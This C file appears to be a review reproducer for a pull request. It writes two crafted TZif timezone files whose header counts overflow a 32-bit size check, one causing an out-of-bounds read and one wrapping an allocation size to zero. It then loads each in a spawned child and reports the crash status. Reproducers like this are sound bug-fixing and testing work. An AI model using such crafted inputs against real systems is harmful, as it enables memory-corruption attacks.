// review reproducer for PR #83: TZif header counts overflow the 32-bit size check (libc/src/tz.c load_buf)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <time.h>
#include <spawn.h>
#include <sys/wait.h>
static unsigned char *put32(unsigned char *p, unsigned long v) { p[0] = v >> 24; p[1] = v >> 16; p[2] = v >> 8; p[3] = v; return p + 4; }
static void mk(const char *path, unsigned long timec, unsigned long isstd, unsigned long isut) {
  unsigned char b[64]; memset(b, 0, sizeof b);
  memcpy(b, "TZif", 4); /* version 1: 32-bit transition times */
  unsigned char *p = b + 20;
  p = put32(p, isut); p = put32(p, isstd); p = put32(p, 0 /* leapc */); p = put32(p, timec); p = put32(p, 1 /* typec */); p = put32(p, 4 /* charc */);
  int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644); write(fd, b, 64); close(fd);
}
int main(int argc, char **argv) {
  if (argc > 1) { /* child: load the zone named by TZ */
    time_t t = 1700000000; struct tm tm;
    localtime_r(&t, &tm);
    printf("child %s: localtime ok, off %ld zone \"%.20s\" tzname[0] \"%.20s\"\n", argv[1], tm.tm_gmtoff, tm.tm_zone, tzname[0]);
    return 0;
  }
  /* A: timec 4000 (20000 bytes of transitions) but isstd + isut wrap the size to 20: reads past the 64-byte buffer */
  mk("/tmp/tzA", 4000, 0x7fffffffUL, 2147463659UL);
  /* B: timec 0x20000000: timec*4 and timec*8 (the malloc size) wrap to 0 */
  mk("/tmp/tzB", 0x20000000UL, 0x30000005UL, 0x30000005UL);
  const char *names[] = {"A", "B"}, *envs[] = {"TZ=/tmp/tzA", "TZ=/tmp/tzB"};
  for (int i = 0; i < 2; i++) {
    char *av[] = {"revtz", (char *)names[i], 0}, *ev[] = {(char *)envs[i], 0};
    pid_t pid; int st = -1;
    if (posix_spawn(&pid, "/bin/revtz", 0, 0, av, ev)) { printf("spawn failed\n"); continue; }
    waitpid(pid, &st, 0);
    printf("variant %s: child status 0x%x (%s %d)\n", names[i], st, WIFEXITED(st) ? "exit" : "signal", WIFEXITED(st) ? WEXITSTATUS(st) : (st & 0x7f));
  }
  return 0;
}
